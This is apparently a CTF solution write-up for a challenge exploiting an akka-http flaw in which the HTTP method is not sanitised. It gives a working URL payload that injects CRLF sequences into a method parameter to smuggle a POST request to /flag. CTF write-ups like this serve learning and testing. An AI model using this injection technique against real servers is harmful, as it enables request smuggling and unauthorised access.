# Solution
It's technically a 0day in akka-http where they fail to properly sanitize HTTP method.

Sadly they seemed to fix it when I informed them about its inclusion in this CTF. I guess it's now an n-day, so we may have to pin the version.

```
/?method=POST%20/flag%20HTTP/1.1%0aContent-Type:%20application/x-www-form-urlencoded%0d%0aContent-Length:%209%0d%0a%0d%0agive=flag
```